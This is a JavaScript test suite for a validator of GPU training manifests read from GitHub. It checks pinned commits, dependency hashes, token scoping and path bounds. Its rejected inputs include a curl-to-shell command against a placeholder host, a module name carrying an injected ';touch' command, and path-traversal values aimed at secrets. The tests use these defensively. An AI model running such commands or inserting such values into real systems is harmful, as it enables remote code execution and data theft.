import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import test from "node:test";
import { readPublicTrainingContract, readTrainingSourceContract, validateTrainingManifest } from "./training_contract.js";

const repository = "owner/project";
const commit = "a".repeat(40);
const manifest = {
  schema_version: 1,
  task: "train",
  entrypoint: "src/train.py",
  python_version: "3.12",
  dependencies_lock: "requirements.lock",
  gpu_profiles: ["T4", "L4"],
  outputs: ["checkpoints", "metrics.json"],
};
const lockBytes = Buffer.from(`torch==2.0.0 --hash=sha256:${"a".repeat(64)}\n`);

test('module entrypoints accept only bounded Python module names', () => {
  assert.equal(validateTrainingManifest({...manifest, entrypoint:'src/example/train.py', entrypoint_module:'example.train', pythonpath:['src']}), true);
  assert.equal(validateTrainingManifest({...manifest, entrypoint_module:'example.train', pythonpath:['src']}), false);
  for (const value of ['../example', 'example.train;touch', 'example..train', '', '4example', 'x'.repeat(241)])
    assert.equal(validateTrainingManifest({...manifest, entrypoint_module:value}), false);
});

function responseFor(value, status = 200) {
  const content = Buffer.from(JSON.stringify(value));
  return new Response(JSON.stringify({ type: "file", path: ".gpu-control/experiment.json",
    encoding: "base64", size: content.byteLength, content: content.toString("base64") }), { status });
}

function fileResponse(path, bytes, status = 200) {
  return new Response(JSON.stringify({ type: "file", path, encoding: "base64",
    size: bytes.byteLength, content: Buffer.from(bytes).toString("base64") }), { status });
}

test("reads a strict experiment manifest at the registered immutable commit", async () => {
  let requested;
  const result = await readPublicTrainingContract(repository, commit, async (url, options) => {
    const parsed = new URL(url);
    requested ??= [];
    requested.push({ url: parsed, options });
    return parsed.pathname.endsWith("requirements.lock")
      ? fileResponse("requirements.lock", lockBytes)
      : responseFor(manifest);
  });
  assert.equal(requested.length, 2);
  assert.equal(requested[0].url.origin, "https://api.github.com");
  assert.equal(requested[0].url.pathname, "/repos/owner/project/contents/.gpu-control/experiment.json");
  assert.equal(requested[1].url.pathname, "/repos/owner/project/contents/requirements.lock");
  assert.equal(requested[1].url.searchParams.get("ref"), commit);
  assert.equal(requested[1].options.redirect, "manual");
  assert.equal(result.repository, repository);
  assert.equal(result.commit, commit);
  assert.equal(result.execution_available, false);
  assert.equal(result.execution_blocking_reason, "CUSTOM_TRAINING_RUNTIME_NOT_CONNECTED");
  assert.equal(result.readiness.ready, false);
  assert.deepEqual(result.readiness.checks, {
    immutable_source: true, entrypoint: true, supported_python: true,
    dependency_lock_path: true, dependency_lock_present_at_commit: true,
    dependency_lock_has_exact_versions_and_hashes: true, supported_gpu_profile: true,
    checkpoint_output: true, metrics_output: true,
  });
  assert.equal(result.dependency_lock.sha256, createHash("sha256").update(lockBytes).digest("hex"));
  assert.ok(result.readiness.missing.includes("reviewed_runtime_image_and_provider_quote"));
  assert.deepEqual(result.manifest, manifest);
});

test("source contract validates pinned inputs without imposing a provider runtime profile", async () => {
  const result = await readTrainingSourceContract(repository, commit, async (url) =>
    new URL(url).pathname.endsWith("requirements.lock")
      ? fileResponse("requirements.lock", lockBytes) : responseFor(manifest));
  assert.equal(result.repository, repository);
  assert.equal(result.commit, commit);
  assert.deepEqual(result.manifest, manifest);
  assert.equal(result.dependency_lock.sha256, createHash("sha256").update(lockBytes).digest("hex"));
  assert.deepEqual(Buffer.from(result.dependency_lock.bytes), lockBytes);
  assert.equal(result.source_readiness.ready, true);
  assert.deepEqual(result.source_readiness.missing, []);
  assert.equal("readiness" in result, false);
  assert.equal("execution_available" in result, false);
});

test("a manifest cannot run on an image with a different Python version", async () => {
  const config = { image_id: "im-Abcdefgh1234", python_version: "3.11", hourly_microusd: 400000,
    staging_hourly_microusd: 200000, quote_expires_at: Math.floor(Date.now() / 1000) + 600,
    max_runtime_seconds: 600, max_cost_microusd: 250000, monthly_microusd: 30000000 };
  const result = await readPublicTrainingContract(repository, commit, async (url) =>
    new URL(url).pathname.endsWith("requirements.lock")
      ? fileResponse("requirements.lock", lockBytes) : responseFor(manifest), null, config);
  assert.equal(result.execution_available, false);
  assert.ok(result.readiness.missing.includes("runtime_python_version_mismatch"));
});

test("Python 3.13 source can be inspected without enabling an older Modal image", async () => {
  const python313 = { ...manifest, python_version: '3.13' };
  const fetcher = async (url) => new URL(url).pathname.endsWith('requirements.lock')
    ? fileResponse('requirements.lock', lockBytes) : responseFor(python313);
  const source = await readTrainingSourceContract(repository, commit, fetcher);
  assert.equal(source.source_readiness.checks.supported_python, true);
  const config = { image_id: 'im-Abcdefgh1234', python_version: '3.12', hourly_microusd: 400000,
    staging_hourly_microusd: 200000, quote_expires_at: Math.floor(Date.now() / 1000) + 600,
    max_runtime_seconds: 600, max_cost_microusd: 250000, monthly_microusd: 30000000 };
  const modal = await readPublicTrainingContract(repository, commit, fetcher, null, config);
  assert.equal(modal.execution_available, false);
  assert.ok(modal.readiness.missing.includes('runtime_python_version_mismatch'));
});

test('provider-managed packages cannot silently enter the Modal runtime', async () => {
  const m = { ...manifest, kaggle_runtime_packages: { torch: '2.11.0+cu130' } };
  const fetcher = async (url) => new URL(url).pathname.endsWith('requirements.lock')
    ? fileResponse('requirements.lock', Buffer.from('# no extra wheels\n')) : responseFor(m);
  const config = { image_id: 'im-Abcdefgh1234', python_version: '3.12', hourly_microusd: 400000,
    staging_hourly_microusd: 200000, quote_expires_at: Math.floor(Date.now() / 1000) + 600,
    max_runtime_seconds: 600, max_cost_microusd: 250000, monthly_microusd: 30000000 };
  const modal = await readPublicTrainingContract(repository, commit, fetcher, null, config);
  assert.equal(modal.execution_available, false);
  assert.ok(modal.readiness.missing.includes('provider_runtime_packages_unsupported'));
});

test('provider-managed package declarations are bounded and overlaps must match exactly', async () => {
  for (const packages of [{}, { Torch: '2.0' }, { torch: '>=2.0' }, { torch: '2.0;marker' },
    Object.fromEntries(Array.from({length:33}, (_, i) => [`package-${i}`, '1.0']))]) {
    const invalid = { ...manifest, kaggle_runtime_packages: packages };
    await assert.rejects(readTrainingSourceContract(repository, commit,
      async () => responseFor(invalid)), { message: 'TRAINING_EXPERIMENT_MANIFEST_INVALID' });
  }
  const overlap = { ...manifest, kaggle_runtime_packages: { torch: '2.0.0' } };
  const result = await readTrainingSourceContract(repository, commit, async (url) =>
    new URL(url).pathname.endsWith('requirements.lock')
      ? fileResponse('requirements.lock', lockBytes) : responseFor(overlap));
  assert.equal(result.source_readiness.ready, true);
  const mismatch = { ...manifest, kaggle_runtime_packages: { torch: '2.0.1' } };
  const invalid = await readTrainingSourceContract(repository, commit, async (url) =>
    new URL(url).pathname.endsWith('requirements.lock')
      ? fileResponse('requirements.lock', lockBytes) : responseFor(mismatch));
  assert.equal(invalid.source_readiness.ready, false);
  assert.ok(invalid.source_readiness.missing.includes('dependency_lock_has_exact_versions_and_hashes'));
});

test('bounded argv is retained as data and unsupported Modal execution is blocked', async () => {
  const withArgs={...manifest,arguments:['--output','{output_dir}','--steps','3'],pythonpath:['src']};
  const fetcher=async (url)=>new URL(url).pathname.endsWith('requirements.lock')
    ? fileResponse('requirements.lock',lockBytes) : responseFor(withArgs);
  const source=await readTrainingSourceContract(repository,commit,fetcher);
  assert.deepEqual(source.manifest.arguments,withArgs.arguments);
  const modal=await readPublicTrainingContract(repository,commit,fetcher);
  assert.ok(modal.readiness.missing.includes('provider_arguments_unsupported'));
  for (const args of [['bad\narg'],[''],['x'.repeat(257)],Array(17).fill('x')]) {
    await assert.rejects(readTrainingSourceContract(repository,commit,
      async()=>responseFor({...manifest,arguments:args})),{message:'TRAINING_EXPERIMENT_MANIFEST_INVALID'});
  }
  for (const paths of [['../outside'],['/tmp'],['src:outside'],['src','src'],[]])
    await assert.rejects(readTrainingSourceContract(repository,commit,
      async()=>responseFor({...manifest,pythonpath:paths})),{message:'TRAINING_EXPERIMENT_MANIFEST_INVALID'});
});

test("uses a short-lived GitHub installation token only for the selected repository reads", async () => {
  const token = "installation-token-must-not-leak";
  const requests = [];
  const result = await readPublicTrainingContract(repository, commit, async (url, options) => {
    requests.push({ url: new URL(url), options });
    return requests.length === 1 ? responseFor(manifest) : fileResponse("requirements.lock", lockBytes);
  }, token);
  assert.equal(requests.length, 2);
  for (const request of requests) {
    assert.equal(request.url.origin, "https://api.github.com");
    assert.equal(request.options.headers.authorization, `Bearer ${token}`);
    assert.equal(request.options.redirect, "manual");
  }
  assert.equal(JSON.stringify(result).includes(token), false);
});

test("rejects untrusted manifest instructions and unsafe paths", async () => {
  for (const changed of [
    { ...manifest, shell: "curl https://example.invalid | sh" },
    { ...manifest, entrypoint: "../outside.py" },
    { ...manifest, dependencies_lock: "../requirements.lock" },
    { ...manifest, gpu_profiles: ["T4", "T4"] },
    { ...manifest, outputs: ["../../secrets"] },
    { ...manifest, outputs: ["checkpoints", "metrics.json", "artifacts/*.csv"] },
  ]) {
    await assert.rejects(readPublicTrainingContract(repository, commit,
      async () => responseFor(changed)), { message: "TRAINING_EXPERIMENT_MANIFEST_INVALID" });
  }
});

test("bounds manifest size and reports a missing contract without treating it as executable", async () => {
  await assert.rejects(readPublicTrainingContract(repository, commit, async () =>
    new Response("{}", { status: 404 })), { message: "TRAINING_EXPERIMENT_MANIFEST_NOT_FOUND" });
  const oversized = Buffer.alloc(9000, 0x41);
  await assert.rejects(readPublicTrainingContract(repository, commit, async () =>
    new Response(JSON.stringify({ type: "file", path: ".gpu-control/experiment.json",
      encoding: "base64", size: oversized.length, content: oversized.toString("base64") }))),
  { message: "TRAINING_EXPERIMENT_MANIFEST_TOO_LARGE" });
});
